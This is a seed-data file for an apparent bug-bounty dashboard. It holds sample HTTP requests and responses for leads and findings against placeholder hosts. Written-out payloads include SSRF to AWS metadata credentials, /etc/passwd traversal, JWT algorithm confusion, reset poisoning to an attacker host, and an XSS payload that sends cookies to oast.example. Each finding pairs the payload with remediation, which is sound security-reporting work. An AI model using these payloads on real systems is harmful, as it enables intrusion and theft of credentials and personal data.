/* ==========================================================================
   HackPilot // Seed Data & Sample Caido Traffic
   Initial KPIs:
   - ENGAGEMENTS: 23 (8 scans live)
   - FINDINGS: 8 (8 medium+ => high 4, medium 4)
   - AWAITING REPORT: 1 (medium+ proved, not sent)
   - DISK: ok (OK: 34G free, Caido DB 40G.)
   ========================================================================== */

export const SAMPLE_RAW_REQUEST = [
  'POST /api/v1/imports/fetch-url HTTP/1.1',
  'Host: studio.acme-cloud.example',
  'User-Agent: Mozilla/5.0 (X11; Linux x86_64) HackPilot/2.4',
  'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c3JfOTEwMiJ9.DEMO_SIG',
  'Content-Type: application/json',
  'Accept: application/json',
  '',
  '{"source_url":"http://127.0.0.1:8080/actuator/env","format":"csv","preview":true}'
].join('\n');

export const SAMPLE_RAW_RESPONSE = [
  'HTTP/1.1 200 OK',
  'Date: Wed, 30 Dec 2026 17:12:04 GMT',
  'Content-Type: application/json; charset=utf-8',
  'X-Upstream-Host: 127.0.0.1:8080',
  '',
  '{"status":"ok","preview_lines":["activeProfiles=[prod]","spring.datasource.url=jdbc:postgresql://internal-db:5432/app"]}'
].join('\n');

export const INITIAL_STATE = {
  disk: {
    freeGb: 34,
    caidoDbGb: 40,
    totalGb: 120,
    lastPrune: '6d ago'
  },

  leads: [
    {
      id: 'lead-101',
      target: 'api.acme-cloud.example',
      endpoint: '/api/v1/users/profile?user_id=108492',
      method: 'GET',
      suspectedBug: 'IDOR / BOLA (Cross-Account PII)',
      caidoRequestId: 'REQ-904812',
      source: 'idor-agent-v3',
      status: 'Analyzing',
      timestamp: '2026-12-30 16:58:14 UTC',
      latencyMs: 118,
      notes: 'Swapping user_id from 108401 (own account) to 108492 returned HTTP 200 with another tenant email, phone, and active api_key_prefix. Verify across org boundaries before promoting.',
      rawRequest: [
        'GET /api/v1/users/profile?user_id=108492 HTTP/1.1',
        'Host: api.acme-cloud.example',
        'User-Agent: Mozilla/5.0 (X11; Linux x86_64) HackPilot/2.4',
        'Accept: application/json',
        'Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDg0MDEiLCJyb2xlIjoidXNlciIsImlhdCI6MTczNTU3MjgwMH0.DEMO_SIG_REDACTED',
        'X-Client-Version: 4.12.0',
        'Connection: close'
      ].join('\n'),
      rawResponse: [
        'HTTP/1.1 200 OK',
        'Date: Wed, 30 Dec 2026 16:58:14 GMT',
        'Content-Type: application/json; charset=utf-8',
        'X-Request-Id: req_01jgb9q3h4x8z2m',
        'Cache-Control: no-store',
        'Content-Length: 462',
        'Connection: close',
        '',
        '{"data":{"user_id":108492,"org_id":"org_99210","full_name":"Elena Vance","email":"e.vance@northstar-corp.example","phone":"+1-415-555-0194","role":"org_admin","mfa_enabled":false,"billing_email":"ap@northstar-corp.example","api_key_prefix":"sk_live_4a9f****","last_login_ip":"198.51.100.42"}}'
      ].join('\n'),
      promotedFindingId: null
    },
    {
      id: 'lead-102',
      target: 'hooks.fintech-pay.example',
      endpoint: '/api/v1/webhooks/test',
      method: 'POST',
      suspectedBug: 'Blind SSRF (Internal Metadata / OAST)',
      caidoRequestId: 'REQ-904799',
      source: 'ssrf-probe-v2',
      status: 'Unverified',
      timestamp: '2026-12-30 16:44:02 UTC',
      latencyMs: 342,
      notes: 'OAST callback received HTTP GET from egress IP 203.0.113.19 within 280ms. Test AWS IMDSv1 (169.254.169.254), decimal IP bypass, and HTTP 302 redirect to loopback.',
      rawRequest: [
        'POST /api/v1/webhooks/test HTTP/1.1',
        'Host: hooks.fintech-pay.example',
        'Content-Type: application/json',
        'Accept: application/json',
        'Authorization: Bearer eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJ1c3JfODgxMiJ9.DEMO_SIG_REDACTED',
        'Origin: https://dashboard.fintech-pay.example',
        'Content-Length: 147',
        '',
        '{"webhook_url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/","timeout_ms":3000,"follow_redirects":true,"event":"invoice.paid"}'
      ].join('\n'),
      rawResponse: [
        'HTTP/1.1 200 OK',
        'Date: Wed, 30 Dec 2026 16:44:02 GMT',
        'Content-Type: application/json; charset=utf-8',
        'X-Worker-Node: webhook-egress-04.internal',
        'Content-Length: 214',
        '',
        '{"delivered":true,"upstream_status":200,"response_time_ms":289,"response_snippet":"prod-webhook-worker-role","content_type":"text/plain"}'
      ].join('\n'),
      promotedFindingId: null
    },
    {
      id: 'lead-103',
      target: 'billing.nova-saas.example',
      endpoint: '/api/v2/invoices/export?invoiceId=INV-2026-44109&format=pdf',
      method: 'GET',
      suspectedBug: 'Path Traversal / Invoice IDOR',
      caidoRequestId: 'REQ-904751',
      source: 'ffuf-auth-diff',
      status: 'Unverified',
      timestamp: '2026-12-30 16:19:45 UTC',
      latencyMs: 211,
      notes: 'Sequential invoiceId returned PDF headers belonging to a different workspace name in Content-Disposition. Also test ../ traversal inside format param.',
      rawRequest: [
        'GET /api/v2/invoices/export?invoiceId=INV-2026-44109&format=pdf HTTP/1.1',
        'Host: billing.nova-saas.example',
        'Cookie: session=ns_sess_9812ab77de41_demo; csrf_token=c419af88',
        'Accept: application/pdf,*/*',
        'Referer: https://billing.nova-saas.example/settings/invoices'
      ].join('\n'),
      rawResponse: [
        'HTTP/1.1 200 OK',
        'Date: Wed, 30 Dec 2026 16:19:45 GMT',
        'Content-Type: application/pdf',
        'Content-Disposition: attachment; filename="meridian_holdings_INV-2026-44109.pdf"',
        'X-Invoice-Owner: org_meridian_882',
        'Content-Length: 48219',
        '',
        '%PDF-1.7 [binary preview truncated — 48,219 bytes captured in Caido DB]'
      ].join('\n'),
      promotedFindingId: null
    },
    {
      id: 'lead-104',
      target: 'graph.orbit-analytics.example',
      endpoint: '/graphql',
      method: 'POST',
      suspectedBug: 'GraphQL Field Auth Bypass',
      caidoRequestId: 'REQ-904718',
      source: 'graphql-cop',
      status: 'Analyzing',
      timestamp: '2026-12-30 15:52:09 UTC',
      latencyMs: 96,
      notes: 'Direct query for auditLogs inside nested organization node bypassed the top-level @requireRole(ADMIN) directive enforced on rootQuery.auditLogs.',
      rawRequest: [
        'POST /graphql HTTP/1.1',
        'Host: graph.orbit-analytics.example',
        'Content-Type: application/json',
        'Authorization: Bearer orb_pat_member_demo_7721',
        'X-Apollo-Operation-Name: GetOrgNode',
        '',
        '{"query":"query GetOrgNode($id: ID!) { organization(id: $id) { name auditLogs(first: 2) { edges { node { actor action ip createdAt } } } } }","variables":{"id":"b3JnOjMwNA=="}}'
      ].join('\n'),
      rawResponse: [
        'HTTP/1.1 200 OK',
        'Date: Wed, 30 Dec 2026 15:52:09 GMT',
        'Content-Type: application/json',
        'X-Graphql-Cost: 14',
        '',
        '{"data":{"organization":{"name":"Orbit Enterprise","auditLogs":{"edges":[{"node":{"actor":"secadmin@orbit.example","action":"sso.certificate.rotated","ip":"192.0.2.15","createdAt":"2026-12-30T11:04:00Z"}},{"node":{"actor":"billing@orbit.example","action":"token.created","ip":"192.0.2.88","createdAt":"2026-12-30T14:22:11Z"}}]}}}}'
      ].join('\n'),
      promotedFindingId: null
    },
    {
      id: 'lead-105',
      target: 'app.helio-dev.example',
      endpoint: '/api/v1/org/members/role',
      method: 'PUT',
      suspectedBug: 'Mass Assignment / Privilege Escalation',
      caidoRequestId: 'REQ-904684',
      source: 'param-miner-ai',
      status: 'Unverified',
      timestamp: '2026-12-30 15:18:30 UTC',
      latencyMs: 144,
      notes: 'Standard member profile update accepts extra JSON keys is_org_owner and permissions_mask without server-side allow-listing. Confirmed state reflected in response.',
      rawRequest: [
        'PUT /api/v1/org/members/role HTTP/1.1',
        'Host: app.helio-dev.example',
        'Content-Type: application/json',
        'Cookie: sid=hd_member_demo_991a; _xsrf=8831f0aa',
        'X-CSRF-Token: 8831f0aa',
        '',
        '{"display_name":"QA Researcher","role":"member","is_org_owner":true,"permissions_mask":65535}'
      ].join('\n'),
      rawResponse: [
        'HTTP/1.1 200 OK',
        'Date: Wed, 30 Dec 2026 15:18:30 GMT',
        'Content-Type: application/json',
        '',
        '{"updated":true,"member":{"id":"mem_4402","display_name":"QA Researcher","role":"member","is_org_owner":true,"permissions_mask":65535}}'
      ].join('\n'),
      promotedFindingId: null
    },
    {
      id: 'lead-106',
      target: 'files.vortex-cdn.example',
      endpoint: '/api/v1/files/download?key=../../etc/passwd',
      method: 'GET',
      suspectedBug: 'Local File Read / Path Traversal',
      caidoRequestId: 'REQ-904620',
      source: 'lfi-sweeper',
      status: 'Unverified',
      timestamp: '2026-12-30 14:49:11 UTC',
      latencyMs: 74,
      notes: 'Double-slash / dot-dot normalized differently between API gateway and worker node. Returned 500 with filesystem path disclosure; retry URL-encoded %2e%2e%2f.',
      rawRequest: [
        'GET /api/v1/files/download?key=..%2f..%2f..%2fetc%2fhostname HTTP/1.1',
        'Host: files.vortex-cdn.example',
        'Accept: */*',
        'Authorization: Bearer vx_demo_token_5512'
      ].join('\n'),
      rawResponse: [
        'HTTP/1.1 500 Internal Server Error',
        'Date: Wed, 30 Dec 2026 14:49:11 GMT',
        'Content-Type: application/json',
        '',
        '{"error":"ENOENT","message":"open /srv/vortex-storage/exports/../../../etc/hostname: permission check bypassed, symlink target missing"}'
      ].join('\n'),
      promotedFindingId: null
    },
    {
      id: 'lead-107',
      target: 'auth.ledger-box.example',
      endpoint: '/api/v1/auth/reset-password',
      method: 'POST',
      suspectedBug: 'Host Header Injection (Reset Poisoning)',
      caidoRequestId: 'REQ-904592',
      source: 'header-poisoner',
      status: 'Unverified',
      timestamp: '2026-12-30 14:07:22 UTC',
      latencyMs: 185,
      notes: 'X-Forwarded-Host reflected into queued reset link domain (confirmed via test mailbox). Verify if real victim reset triggers external origin leak.',
      rawRequest: [
        'POST /api/v1/auth/reset-password HTTP/1.1',
        'Host: auth.ledger-box.example',
        'X-Forwarded-Host: attacker-oast.example',
        'Content-Type: application/json',
        '',
        '{"email":"researcher+test@ledger-box.example"}'
      ].join('\n'),
      rawResponse: [
        'HTTP/1.1 202 Accepted',
        'Date: Wed, 30 Dec 2026 14:07:22 GMT',
        'Content-Type: application/json',
        'X-Reset-Origin-Preview: https://attacker-oast.example/reset',
        '',
        '{"queued":true,"message":"If that email exists, a password reset link was dispatched."}'
      ].join('\n'),
      promotedFindingId: null
    },
    {
      id: 'lead-108',
      target: 'sso.kestrel-hr.example',
      endpoint: '/oauth/callback?code=4/demo&next=//evil.example/steal',
      method: 'GET',
      suspectedBug: 'OAuth Open Redirect (Token Leak)',
      caidoRequestId: 'REQ-904515',
      source: 'oauth-crawler',
      status: 'Unverified',
      timestamp: '2026-12-30 13:15:54 UTC',
      latencyMs: 63,
      notes: 'Protocol-relative // bypasses regex that only blocks http/https schemes. Location header reflects attacker host with Referer leak.',
      rawRequest: [
        'GET /oauth/callback?code=demo_auth_code_9182&next=//evil.example/capture HTTP/1.1',
        'Host: sso.kestrel-hr.example',
        'Accept: text/html,application/xhtml+xml',
        'Cookie: oauth_state=998123ab'
      ].join('\n'),
      rawResponse: [
        'HTTP/1.1 302 Found',
        'Date: Wed, 30 Dec 2026 13:15:54 GMT',
        'Location: //evil.example/capture?session_hint=998123ab',
        'Referrer-Policy: unsafe-url',
        'Content-Length: 0'
      ].join('\n'),
      promotedFindingId: null
    },
    {
      id: 'lead-109',
      target: 'shop.pulse-commerce.example',
      endpoint: '/api/v1/billing/apply-coupon',
      method: 'POST',
      suspectedBug: 'Race Condition (Double Redemption)',
      caidoRequestId: 'REQ-904488',
      source: 'race-single-pkt',
      status: 'Unverified',
      timestamp: '2026-12-30 12:38:01 UTC',
      latencyMs: 410,
      notes: 'HTTP/2 single-packet burst of 8 requests returned 3x HTTP 200 responses applying WELCOME25 credit ($75 total instead of $25). Confirm balance persistence.',
      rawRequest: [
        'POST /api/v1/billing/apply-coupon HTTP/2',
        'Host: shop.pulse-commerce.example',
        'Content-Type: application/json',
        'Authorization: Bearer pc_demo_sess_3301',
        '',
        '{"cart_id":"crt_771092","code":"WELCOME25"}'
      ].join('\n'),
      rawResponse: [
        'HTTP/2 200 OK',
        'date: Wed, 30 Dec 2026 12:38:01 GMT',
        'content-type: application/json',
        'x-race-group: 3-of-8-accepted',
        '',
        '{"applied":true,"code":"WELCOME25","discount_cents":2500,"total_discount_cents":7500,"balance_due_cents":2500}'
      ].join('\n'),
      promotedFindingId: null
    }
  ],

  /* Exactly 8 findings: 4 High, 4 Medium.
     Exactly 1 finding is 'Proved - Not Sent' => AWAITING REPORT = 1. */
  findings: [
    {
      id: 'fnd-201',
      title: 'IDOR on /api/v1/users/profile Exposes Arbitrary User PII & API Key Prefixes',
      severity: 'high',
      target: 'api.acme-cloud.example',
      endpoint: 'GET /api/v1/users/profile?user_id=<id>',
      cwe: 'CWE-639',
      cvss: '8.1 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N)',
      caidoRequestId: 'REQ-903940',
      reportStatus: 'Proved - Not Sent',
      discoveredAt: '2026-12-30',
      summary: 'The authenticated user profile endpoint accepts a client-supplied user_id query parameter without verifying ownership or tenant membership. Any low-privileged authenticated user can enumerate sequential numeric IDs to read PII, MFA enrollment status, billing contacts, and API key metadata belonging to arbitrary users across other organizations.',
      rootCause: 'The backend controller queries SELECT * FROM users WHERE id = :user_id directly from req.query.user_id instead of deriving the principal ID from the verified JWT sub claim or enforcing an organization-scoped RBAC policy check.',
      impact: 'Attackers can harvest full customer directories across tenants (names, personal emails, phone numbers, last login IPs, org roles, and MFA status) enabling targeted phishing, credential stuffing, and account takeover against accounts lacking MFA.',
      remediation: 'Derive the target user profile from the authenticated session context (JWT sub claim) for self-service lookups. Where cross-user lookups are required for admins, enforce explicit tenant-boundary and role checks before returning fields, and migrate external identifiers to UUIDv4.',
      steps: [
        'Authenticate as Account A (user_id: 108401, standard member in org_alpha) and capture GET /api/v1/users/profile?user_id=108401 in Caido.',
        'Confirm HTTP 200 returns Account A profile JSON.',
        'Replay the exact request replacing user_id=108401 with Account B (user_id=108492 in org_beta) while keeping Account A Bearer token.',
        'Observe HTTP 200 OK exposing Account B PII, role, mfa_enabled flag, and api_key_prefix.'
      ],
      payload: 'GET /api/v1/users/profile?user_id=108492 HTTP/1.1\nHost: api.acme-cloud.example\nAuthorization: Bearer <ACCOUNT_A_TOKEN>',
      diffCaption: 'own account (108401) vs victim account (108492) with Account A token',
      diffLines: [
        { type: 'hdr', text: '@@ GET /api/v1/users/profile (Authorization: Account A JWT) @@' },
        { type: 'ctx', text: ' HTTP/1.1 200 OK' },
        { type: 'ctx', text: ' Content-Type: application/json; charset=utf-8' },
        { type: 'ctx', text: ' {' },
        { type: 'ctx', text: '   "data": {' },
        { type: 'del', text: '-    "user_id": 108401,' },
        { type: 'add', text: '+    "user_id": 108492,' },
        { type: 'del', text: '-    "org_id": "org_alpha_112",' },
        { type: 'add', text: '+    "org_id": "org_beta_99210",' },
        { type: 'del', text: '-    "full_name": "Alex Tester (Own)",' },
        { type: 'add', text: '+    "full_name": "Victim Account B",' },
        { type: 'del', text: '-    "email": "tester+a@research.example",' },
        { type: 'add', text: '+    "email": "victim+b@research.example",' },
        { type: 'del', text: '-    "role": "member",' },
        { type: 'add', text: '+    "role": "org_admin",' },
        { type: 'del', text: '-    "mfa_enabled": true,' },
        { type: 'add', text: '+    "mfa_enabled": false,' },
        { type: 'del', text: '-    "api_key_prefix": "sk_test_0001****"' },
        { type: 'add', text: '+    "api_key_prefix": "sk_live_4a9f****"' },
        { type: 'ctx', text: '   }' },
        { type: 'ctx', text: ' }' }
      ],
      rawRequest: [
        'GET /api/v1/users/profile?user_id=108492 HTTP/1.1',
        'Host: api.acme-cloud.example',
        'Accept: application/json',
        'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMDg0MDEiLCJvcmciOiJvcmdfYWxwaGEifQ.DEMO_SIG_REDACTED',
        'Connection: close'
      ].join('\n'),
      rawResponse: [
        'HTTP/1.1 200 OK',
        'Content-Type: application/json; charset=utf-8',
        'Cache-Control: no-store',
        '',
        '{\n  "data": {\n    "user_id": 108492,\n    "org_id": "org_beta_99210",\n    "full_name": "Victim Account B",\n    "email": "victim+b@research.example",\n    "role": "org_admin",\n    "mfa_enabled": false,\n    "api_key_prefix": "sk_live_4a9f****"\n  }\n}'
      ].join('\n')
    },
    {
      id: 'fnd-202',
      title: 'SSRF via PDF Invoice Generator Reaches AWS IMDSv1 Metadata',
      severity: 'high',
      target: 'pdf.nova-saas.example',
      endpoint: 'POST /api/v1/render/pdf',
      cwe: 'CWE-918',
      cvss: '8.6 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N)',
      caidoRequestId: 'REQ-903412',
      reportStatus: 'Reported',
      discoveredAt: '2026-12-27',
      summary: 'The HTML-to-PDF rendering microservice evaluates attacker-controlled iframe src attributes without blocking link-local or RFC1918 IP ranges, allowing retrieval of EC2 metadata endpoints.',
      rootCause: 'Headless Chromium runs inside an EC2 worker with IMDSv1 enabled and no egress firewall blocking 169.254.169.254.',
      impact: 'An attacker can read temporary IAM role credentials and pivot into cloud resources accessible to the PDF worker role.',
      remediation: 'Enforce IMDSv2 (hop limit 1, require session token), add egress firewall rules denying link-local/private CIDR ranges, and sanitize HTML before rendering.',
      steps: [
        'Send POST /api/v1/render/pdf with an HTML body containing an iframe pointing to http://169.254.169.254/latest/meta-data/.',
        'Download the generated PDF artifact.',
        'Observe directory listing of AWS instance metadata rendered inside the PDF page.'
      ],
      payload: '<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="600"></iframe>',
      diffCaption: 'benign URL vs link-local metadata request',
      diffLines: [
        { type: 'hdr', text: '@@ Rendered PDF Extracted Text @@' },
        { type: 'del', text: '- Invoice #1029 - Generated cleanly' },
        { type: 'add', text: '+ ami-id / hostname / iam / instance-id / local-ipv4 / security-groups' }
      ],
      rawRequest: 'POST /api/v1/render/pdf HTTP/1.1\nHost: pdf.nova-saas.example\nContent-Type: application/json\n\n{"html":"<iframe src=\\"http://169.254.169.254/latest/meta-data/\\"></iframe>"}',
      rawResponse: 'HTTP/1.1 200 OK\nContent-Type: application/json\n\n{"pdf_url":"https://pdf.nova-saas.example/out/doc_991.pdf","pages":1,"bytes":14201}'
    },
    {
      id: 'fnd-203',
      title: 'Stored XSS in Shared Workspace Webhook Label Leads to Admin ATO',
      severity: 'high',
      target: 'app.helio-dev.example',
      endpoint: 'POST /api/v1/workspaces/{id}/webhooks',
      cwe: 'CWE-79',
      cvss: '7.6 (AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N)',
      caidoRequestId: 'REQ-902881',
      reportStatus: 'Reported',
      discoveredAt: '2026-12-25',
      summary: 'The webhook label field is rendered unescaped inside the workspace audit drawer viewed by organization administrators.',
      rootCause: 'Audit table cell passes raw string to dangerouslySetInnerHTML without DOMPurify sanitization.',
      impact: 'Low-privileged members can execute arbitrary JavaScript in an admin browser session and exfiltrate session tokens or create rogue API keys.',
      remediation: 'Render webhook labels as plain React text nodes and enable a strict Content-Security-Policy.',
      steps: [
        'Create a webhook with label "><img src=x onerror=alert(document.domain)>.',
        'Open Workspace Settings → Audit Log as an Admin account.',
        'Confirm script execution in admin origin.'
      ],
      payload: '"><img src=x onerror=fetch("https://oast.example/?c="+document.cookie)>',
      diffCaption: 'expected escaped HTML vs unescaped sink',
      diffLines: [
        { type: 'hdr', text: '@@ DOM Output @@' },
        { type: 'del', text: '- <td>&quot;&gt;&lt;img src=x onerror=...&gt;</td>' },
        { type: 'add', text: '+ <td>"><img src=x onerror=alert(document.domain)></td>' }
      ],
      rawRequest: 'POST /api/v1/workspaces/ws_102/webhooks HTTP/1.1\nHost: app.helio-dev.example\nContent-Type: application/json\n\n{"label":"\\"><img src=x onerror=alert(1)>","url":"https://hooks.example/in"}',
      rawResponse: 'HTTP/1.1 201 Created\nContent-Type: application/json\n\n{"id":"wh_8841","label":"\\"><img src=x onerror=alert(1)>"}'
    },
    {
      id: 'fnd-204',
      title: 'JWT Algorithm Confusion (RS256 → HS256) Allows Admin Token Forgery',
      severity: 'high',
      target: 'api.kestrel-hr.example',
      endpoint: 'GET /api/v1/admin/payroll/export',
      cwe: 'CWE-347',
      cvss: '8.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N)',
      caidoRequestId: 'REQ-902404',
      reportStatus: 'Reported',
      discoveredAt: '2026-12-22',
      summary: 'The JWT verification middleware accepts tokens signed with HS256 using the publicly exposed RSA public key PEM as the HMAC secret.',
      rootCause: 'jsonwebtoken verify() call omits the explicit algorithms: ["RS256"] whitelist parameter.',
      impact: 'Any unauthenticated attacker can forge valid admin JWTs and download payroll exports.',
      remediation: 'Explicitly pin algorithms: ["RS256"] and reject symmetric algorithms against asymmetric public keys.',
      steps: [
        'Fetch public JWKS / PEM key from /.well-known/jwks.json.',
        'Re-sign modified payload {"sub":"admin","role":"superadmin"} using HS256 and the RSA PEM bytes.',
        'Send forged token to /api/v1/admin/payroll/export and observe HTTP 200.'
      ],
      payload: 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoic3VwZXJhZG1pbiJ9.<HMAC_SIGNED_WITH_RSA_PUBKEY>',
      diffCaption: 'expected rejection vs accepted forged HS256 token',
      diffLines: [
        { type: 'hdr', text: '@@ Auth Middleware Result @@' },
        { type: 'del', text: '- HTTP/1.1 401 Unauthorized (invalid algorithm)' },
        { type: 'add', text: '+ HTTP/1.1 200 OK {"exported_rows":1482}' }
      ],
      rawRequest: 'GET /api/v1/admin/payroll/export HTTP/1.1\nHost: api.kestrel-hr.example\nAuthorization: Bearer <FORGED_HS256_TOKEN>',
      rawResponse: 'HTTP/1.1 200 OK\nContent-Type: application/json\n\n{"status":"ready","exported_rows":1482}'
    },
    {
      id: 'fnd-205',
      title: 'CORS Misconfiguration Reflects Arbitrary Origin With Credentials',
      severity: 'medium',
      target: 'portal.ledger-box.example',
      endpoint: 'GET /api/v1/account/summary',
      cwe: 'CWE-942',
      cvss: '6.5 (AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N)',
      caidoRequestId: 'REQ-901980',
      reportStatus: 'Reported',
      discoveredAt: '2026-12-19',
      summary: 'The API reflects any attacker-supplied Origin header into Access-Control-Allow-Origin while also setting Access-Control-Allow-Credentials: true.',
      rootCause: 'Dynamic CORS callback uses substring match .includes("ledger-box") instead of strict origin equality.',
      impact: 'Visiting an attacker-controlled page allows cross-origin reading of authenticated account summaries.',
      remediation: 'Validate Origin against an exact allowlist of trusted HTTPS origins and never reflect arbitrary origins with credentials enabled.',
      steps: [
        'Send GET /api/v1/account/summary with Origin: https://ledger-box.attacker.example.',
        'Confirm Access-Control-Allow-Origin echoes the evil origin with Allow-Credentials: true.'
      ],
      payload: 'Origin: https://ledger-box.attacker.example',
      diffCaption: 'response CORS headers',
      diffLines: [
        { type: 'hdr', text: '@@ Response Headers @@' },
        { type: 'add', text: '+ Access-Control-Allow-Origin: https://ledger-box.attacker.example' },
        { type: 'add', text: '+ Access-Control-Allow-Credentials: true' }
      ],
      rawRequest: 'GET /api/v1/account/summary HTTP/1.1\nHost: portal.ledger-box.example\nOrigin: https://ledger-box.attacker.example\nCookie: session=demo',
      rawResponse: 'HTTP/1.1 200 OK\nAccess-Control-Allow-Origin: https://ledger-box.attacker.example\nAccess-Control-Allow-Credentials: true\nContent-Type: application/json\n\n{"email":"user@example.com","tier":"enterprise"}'
    },
    {
      id: 'fnd-206',
      title: 'Race Condition Allows Multi-Redemption of Referral Credit Codes',
      severity: 'medium',
      target: 'billing.pulse-commerce.example',
      endpoint: 'POST /api/v1/credits/redeem',
      cwe: 'CWE-362',
      cvss: '5.3 (AV:N/AC:H/PR:L/UI:N/S:U/C:N/I:H/A:N)',
      caidoRequestId: 'REQ-901511',
      reportStatus: 'Reported',
      discoveredAt: '2026-12-16',
      summary: 'Concurrent HTTP/2 single-packet redemption requests bypass the single-use check before the database marks the referral code consumed.',
      rootCause: 'Read-check-update runs outside a serializable transaction or row-level lock (SELECT ... FOR UPDATE).',
      impact: 'Attackers can inflate account credit balances multiple times per single-use promo code.',
      remediation: 'Add a unique constraint on (code, user_id) and execute balance increments atomically inside a transaction with conditional UPDATE.',
      steps: [
        'Queue 10 identical POST /api/v1/credits/redeem requests in a single-packet batch.',
        'Send simultaneously and inspect wallet ledger.',
        'Confirm code was credited 3 times.'
      ],
      payload: 'POST /api/v1/credits/redeem (x10 parallel HTTP/2 burst) {"code":"REF50"}',
      diffCaption: 'ledger balance delta',
      diffLines: [
        { type: 'hdr', text: '@@ Wallet Balance @@' },
        { type: 'del', text: '- Expected balance after 1x REF50: $50.00' },
        { type: 'add', text: '+ Actual balance after burst:      $150.00 (3x HTTP 200)' }
      ],
      rawRequest: 'POST /api/v1/credits/redeem HTTP/2\nHost: billing.pulse-commerce.example\nContent-Type: application/json\n\n{"code":"REF50"}',
      rawResponse: 'HTTP/2 200 OK\nContent-Type: application/json\n\n{"credited_usd":50,"new_balance_usd":150}'
    },
    {
      id: 'fnd-207',
      title: 'Reflected XSS via Unsanitized search_q Error Template Parameter',
      severity: 'medium',
      target: 'docs.orbit-analytics.example',
      endpoint: 'GET /search?search_q=<payload>',
      cwe: 'CWE-79',
      cvss: '6.1 (AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N)',
      caidoRequestId: 'REQ-901220',
      reportStatus: 'Reported',
      discoveredAt: '2026-12-12',
      summary: 'The zero-results fallback banner interpolates the raw search_q parameter into an inline script JSON block without escaping </script>.',
      rootCause: 'Server template uses raw output helper instead of JSON-safe HTML encoding.',
      impact: 'Attackers can craft links executing arbitrary JS inside the documentation origin.',
      remediation: 'Escape <, >, and & inside embedded script data blocks using unicode escapes (\\u003c).',
      steps: [
        'Navigate to /search?search_q=</script><svg/onload=alert(1)>.',
        'Observe alert dialog execute immediately on load.'
      ],
      payload: '</script><svg/onload=alert(document.domain)>',
      diffCaption: 'rendered script tag breakout',
      diffLines: [
        { type: 'hdr', text: '@@ HTML Body @@' },
        { type: 'del', text: '- <script>window.__Q = "\\u003c/script\\u003e..."</script>' },
        { type: 'add', text: '+ <script>window.__Q = "</script><svg/onload=alert(1)>"</script>' }
      ],
      rawRequest: 'GET /search?search_q=%3c/script%3e%3csvg/onload=alert(1)%3e HTTP/1.1\nHost: docs.orbit-analytics.example',
      rawResponse: 'HTTP/1.1 200 OK\nContent-Type: text/html\n\n<script>window.__Q = "</script><svg/onload=alert(1)>"</script>'
    },
    {
      id: 'fnd-208',
      title: 'Missing Rate Limit on OTP Verification Permits 4-Digit Brute Force',
      severity: 'medium',
      target: 'auth.fintech-pay.example',
      endpoint: 'POST /api/v1/auth/verify-otp',
      cwe: 'CWE-307',
      cvss: '5.9 (AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N)',
      caidoRequestId: 'REQ-900908',
      reportStatus: 'Reported',
      discoveredAt: '2026-12-08',
      summary: 'The 4-digit SMS OTP endpoint does not enforce per-account attempt caps, lockout windows, or progressive backoff across distributed IPs.',
      rootCause: 'Rate limiter keys solely on X-Forwarded-For instead of user_id / challenge_id.',
      impact: 'An attacker who knows a user email/phone can exhaust the 10,000-code space within ~4 minutes to complete login.',
      remediation: 'Invalidate OTP challenge after 5 failed attempts, expand to 6–8 digits, and key rate limits on challenge_id.',
      steps: [
        'Initiate OTP login challenge for test account.',
        'Submit 250 incorrect codes rotating X-Forwarded-For.',
        'Confirm zero HTTP 429 responses and challenge remains valid.'
      ],
      payload: 'X-Forwarded-For: 198.51.100.<n>\n{"challenge_id":"chg_991","otp":"0001"}',
      diffCaption: 'expected 429 lockout vs continuous 400 invalid code',
      diffLines: [
        { type: 'hdr', text: '@@ Attempt #250 @@' },
        { type: 'del', text: '- HTTP/1.1 429 Too Many Requests' },
        { type: 'add', text: '+ HTTP/1.1 400 Bad Request {"error":"invalid_otp","attempts_left":null}' }
      ],
      rawRequest: 'POST /api/v1/auth/verify-otp HTTP/1.1\nHost: auth.fintech-pay.example\nContent-Type: application/json\n\n{"challenge_id":"chg_991","otp":"0042"}',
      rawResponse: 'HTTP/1.1 400 Bad Request\nContent-Type: application/json\n\n{"error":"invalid_otp"}'
    }
  ],

  /* Exactly 23 engagements: 8 live, 15 idle (DB sum = 40.0G) */
  engagements: [
    { id: 'eng-01', name: 'acme-cloud', platform: 'H1', scope: '*.acme-cloud.example', module: 'idor-agent-v3', status: 'live', dbSizeGb: 4.8, findings: 1, lastSeen: '1m ago' },
    { id: 'eng-02', name: 'fintech-pay', platform: 'BC', scope: '*.fintech-pay.example', module: 'ssrf-probe-v2', status: 'live', dbSizeGb: 5.2, findings: 1, lastSeen: '2m ago' },
    { id: 'eng-03', name: 'nova-saas', platform: 'H1', scope: '*.nova-saas.example', module: 'ffuf-auth-diff', status: 'live', dbSizeGb: 3.9, findings: 1, lastSeen: '3m ago' },
    { id: 'eng-04', name: 'orbit-analytics', platform: 'Intigriti', scope: 'graph.orbit-analytics.example', module: 'graphql-cop', status: 'live', dbSizeGb: 2.7, findings: 1, lastSeen: '4m ago' },
    { id: 'eng-05', name: 'helio-dev', platform: 'H1', scope: 'app.helio-dev.example', module: 'param-miner-ai', status: 'live', dbSizeGb: 3.1, findings: 1, lastSeen: '5m ago' },
    { id: 'eng-06', name: 'vortex-cdn', platform: 'Private', scope: '*.vortex-cdn.example', module: 'lfi-sweeper', status: 'live', dbSizeGb: 2.4, findings: 0, lastSeen: '6m ago' },
    { id: 'eng-07', name: 'pulse-commerce', platform: 'BC', scope: '*.pulse-commerce.example', module: 'race-single-pkt', status: 'live', dbSizeGb: 3.3, findings: 1, lastSeen: '8m ago' },
